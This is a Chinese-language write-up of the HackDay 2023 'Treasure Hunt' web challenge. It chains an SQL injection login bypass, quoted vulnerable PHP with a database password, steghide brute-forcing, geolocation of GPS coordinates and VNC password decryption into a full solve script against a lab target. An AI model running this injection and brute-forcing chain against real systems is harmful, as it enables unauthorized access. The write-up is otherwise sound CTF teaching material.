# Treasure Hunt — Writeup

## 题目信息
- **比赛**: HackDay Qualifications 2023
- **类别**: Web (167 pts)
- **作者**: Yam
- **Flag 格式**: `HACKDAY{***REDACTED***}` (32 位十六进制 MD5 风格)
- **服务**: HTTP (port 80) + VNC (port 5901)
- **目标**: 通过 Web 端 SQL 注入 → 登录 → 图片隐写提取 GPS 坐标 → GEOINT 查到历史地名 → 用地名前 8 字符作为 VNC 密码 → 在 VNC 桌面壁纸上读取 flag

## 题目背景
> "Before being executed for his crimes, the galactic pirate Gold D Adler reportedly said the words: You want my treasure? You can have it! I left everything I gathered together in one place! Now you just have to find it!"

名字 "Gold D Adler" 影射《海贼王》中的 "Gol D. Roger"。flag 显示在 VNC 桌面壁纸上。

---

## 解题流程（共 5 步）

### Step 1 — 侦察与信息收集

#### 1.1 Nmap 端口扫描
```bash
nmap -sV -T4 <TARGET_IP>
```
发现两个开放端口：
- **80/tcp** — HTTP (Apache + PHP + MySQL)
- **5901/tcp** — VNC (TightVNC)

#### 1.2 访问 Web 首页
浏览器访问 `http://<TARGET_IP>/` → 看到一个登录表单 (`index.php`)，要求输入 Username 和 Password。

#### 1.3 查看 robots.txt
```bash
curl http://<TARGET_IP>/robots.txt
```
内容：
```
Disallow: /passwordSuggestionList.txt
```

#### 1.4 下载密码建议列表
```bash
curl http://<TARGET_IP>/passwordSuggestionList.txt
```
内容（9 个候选密码，后续隐写爆破用）：
```
family
jonathan
987654321
computer
estrella
whatever
dragon
vanessa
cookie
```

---

### Step 2 — SQL 注入绕过登录

#### 2.1 漏洞分析
登录表单 POST 到 `index.php`，后端 PHP 代码（关键行）：
```php
$conn = new PDO("mysql:host=127.0.0.1;dbname=employees",'admin','Oi42oTR9SGDFGH');
$username = $_POST["username"];
$password = $_POST["password"];
$md5Password = md5($password);
$stmt = $conn->query("SELECT * FROM users WHERE username='$username' AND password='$md5Password'");
```

漏洞：`$username` 直接拼入 SQL 字符串，**无任何过滤或参数化**。密码虽然做了 MD5，但通过注释掉密码判断即可绕过。

#### 2.2 SQL 注入 Payload
在 **Username** 字段输入（Password 随意填）：
```
' OR 1=1 #
```
注入后的完整 SQL：
```sql
SELECT * FROM users WHERE username='' OR 1=1 #' AND password='<md5>'
```
- `'` 闭合 username 的引号
- `OR 1=1` 永远为真，返回所有行（admin 行）
- `#` 注释掉后面的 `AND password=...` 判断

也可以用 `' OR 1=1 -- `（注意 `--` 后需有空格）。

#### 2.3 用 curl 执行
```bash
curl -v -X POST 'http://<TARGET_IP>/index.php' \
  -d "username=' OR 1=1 %23&password=x" \
  -c /tmp/cookies.txt -b /tmp/cookies.txt
```
> 注意：`#` 在 URL 中需编码为 `%23`。

注入成功后，PHP 设置 `$_SESSION` 并重定向到 `slider.php`。

---

### Step 3 — 图片隐写 (Steganography)

#### 3.1 登录后查看 slider.php
成功登录后跳转到 `slider.php`，页面标题 "My personal collection"，循环展示 30 张太空照片（`images/slides/001.jpg` ~ `030.jpg`）。

#### 3.2 查看 HTML 源码注释
查看 `slider.php` 页面源代码，末尾有两条关键注释：
```html
<!--Note for the booty hunters: nice you're one step closer to my treasure !-->
<!-- Did I ever tell you that I loved pictures ? Those might be more important that what you think :p -->
```
→ 提示：图片中藏有隐写数据。

#### 3.3 下载全部 30 张图片
```bash
mkdir -p /tmp/slides && cd /tmp/slides
for i in $(seq 1 30); do
  printf -v fname "%03d.jpg" "$i"
  curl -s "http://<TARGET_IP>/images/slides/$fname" -o "$fname"
done
ls *.jpg | wc -l   # 应为 30
```

#### 3.4 用 steghide + 密码列表爆破隐写
**关键工具：`steghide`**（不是 stegseek！stegseek 是另一个工具，需要额外安装且在此环境中不可用。直接用系统包安装 steghide 即可）。

安装 steghide：
```bash
apt-get update && apt-get install -y steghide
```

爆破脚本——对每张图尝试 passwordSuggestionList.txt 中每个密码：
```bash
cd /tmp/slides
for img in *.jpg; do
  while IFS= read -r pass; do
    steghide extract -sf "$img" -p "$pass" -xf "/tmp/steg_out_${img%.txt}" -f 2>/dev/null
    if [ $? -eq 0 ]; then
      echo "[+] FOUND: image=$img password=$pass"
      echo "===== Extracted content ====="
      cat "/tmp/steg_out_${img%.txt}"
      echo "============================="
      break
    fi
  done < /tmp/passwordSuggestionList.txt
done
```

#### 3.5 结果
**命中：图片 `017.jpg`，密码 `estrella`**

提取出的隐藏文件内容：
```
Hi swashbuckler, congratulations for coming this far ! 
You can have access to all my wealth in my bank account if you get connected 
to the server. The password is the first 8 letters of the 
name of the historical site where we buried the treasure.
Here are the GPS coordinates of the site.

- - - - - - - - - - - - - - - - - - -
-40.33892996,176.58696554	|
- - - - - - - - - - - - - - - - - - -
```

---

### Step 4 — GEOINT：从 GPS 坐标推导 VNC 密码

#### 4.1 查询 GPS 坐标
将坐标 `-40.33892996, 176.58696554` 输入 Google Maps / OpenStreetMap / 任意反向地理编码服务：
```bash
curl -s "https://nominatim.openstreetmap.org/reverse?format=jsonv2&lat=-40.33892996&lon=176.58696554"
```
结果指向：**Wimbledon Road, Pōrangahau, Hawke's Bay, New Zealand**

#### 4.2 确认历史遗迹
该坐标处有一块路牌，标注着世界上**最长的地名**——一座名为以下的长名山丘：

```
Taumatawhakatangihangakoauauotamateaturipukakapikimaungahoronukupokaiwhenuakitanatahu
```
（85 个字符，毛利语，吉尼斯世界纪录最长地名）

#### 4.3 提取 VNC 密码
取该地名前 **8** 个字母：
```
Taumataw
```
即 **VNC 密码 = `Taumataw`**（注意大小写：首字母大写 T，其余小写）

#### 4.4 验证 VNC 密码（可选）
VNC 密码文件 `/root/.vnc/passwd` 为 8 字节的 DES 加密密文（VNC 标准加密：用固定密钥 DES 加密密码明文）。可用 Python + pycryptodome 验证：
```python
from Crypto.Cipher import DES

def reverse_bits(b):
    r = 0
    for i in range(8):
        if b & (1 << i): r |= (1 << (7 - i))
    return r

# VNC 固定密钥 {23,82,107,6,35,78,88,7}，每字节 bit-reverse 后作为 DES key
key = bytes([reverse_bits(b) for b in [23,82,107,6,35,78,88,7]])
enc = open('/root/.vnc/passwd','rb').read()  # 7b327e6f92e67665
print(DES.new(key, DES.MODE_ECB).decrypt(enc))  # b'Taumataw'
```

---

### Step 5 — 连接 VNC 获取 flag

#### 5.1 连接 VNC 服务器
```bash
# 方法 1: vncviewer (TigerVNC / TightVNC viewer)
vncviewer <TARGET_IP>::5901
# 弹出密码框，输入: Taumataw

# 方法 2: gvncviewer (GTK VNC viewer, 官方 writeup 使用)
gvncviewer <TARGET_IP>:5901

# 方法 3: 用 Python vncdotool 自动化
pip install vncdotool
vncdotool --server <TARGET_IP>::5901 --password Taumataw capture /tmp/screenshot.png
```

#### 5.2 读取 flag
连接 VNC 后，桌面壁纸 (`/usr/share/backgrounds/xfce/background.jpg`，即题目中的 `backgroundFlag.jpg`) 上直接显示 flag 文字。

**Flag（已脱敏）**: `HACKDAY{***REDACTED***}`

> flag 为 `HACKDAY{***REDACTED***}` 格式（如题目示例 `HACKDAY{***REDACTED***}` 所示格式）。

---

## 完整解题命令汇总（一键脚本）

```bash
TARGET="<TARGET_IP>"

# Step 1: 获取密码列表
curl -s "http://$TARGET/robots.txt"
curl -s "http://$TARGET/passwordSuggestionList.txt" -o /tmp/wordlist.txt

# Step 2: SQL 注入登录，保存 session cookie
curl -s -X POST "http://$TARGET/index.php" \
  -d "username=' OR 1=1 %23&password=x" \
  -c /tmp/cookies.txt -b /tmp/cookies.txt -o /dev/null

# Step 3: 下载 30 张图片 + steghide 爆破
mkdir -p /tmp/slides && cd /tmp/slides
for i in $(seq 1 30); do
  printf -v f "%03d.jpg" "$i"
  curl -s -b /tmp/cookies.txt "http://$TARGET/images/slides/$f" -o "$f"
done
apt-get install -y steghide 2>/dev/null
for img in *.jpg; do
  while IFS= read -r pass; do
    steghide extract -sf "$img" -p "$pass" -xf "/tmp/out_$img" -f 2>/dev/null \
      && echo "[+] $img / $pass" && cat "/tmp/out_$img" && break
  done < /tmp/wordlist.txt
done
# → 输出 GPS 坐标 -40.33892996,176.58696554

# Step 4: GEOINT → VNC 密码 = "Taumataw"
#  (Taumata 山丘地名前 8 字母)

# Step 5: 连接 VNC 读取壁纸 flag
vncviewer $TARGET::5901   # 密码: Taumataw
```

---

## 关键技术总结

| 步骤 | 技术 | 关键工具/命令 |
|------|------|--------------|
| 1 | Web 侦察 | `curl`, nmap, robots.txt |
| 2 | SQL 注入 | `' OR 1=1 #` 绕过登录 |
| 3 | 图片隐写 | `steghide extract` + 密码字典爆破 |
| 4 | GEOINT | GPS 反向地理编码 → 最长地名 → 取前 8 字符 |
| 5 | VNC 连接 | `vncviewer` / `gvncideoer` 密码 `Taumataw` |

## 注意事项
- **隐写工具用 `steghide`**，不要用 stegseek（stegseek 需额外从 GitHub 下载，在本环境中不可用且不必要）。直接 `apt-get install steghide` 即可。
- **SQL 注入注释符用 `#`**（MySQL 风格）或 `-- `（注意尾部空格）。URL 中 `#` 需编码为 `%23`。
- **VNC 密码大小写敏感**：`Taumataw`（T 大写，其余小写）。
- 壁纸图片 `backgroundFlag.jpg` 中直接渲染了 flag 文字，VNC 连接后肉眼可见。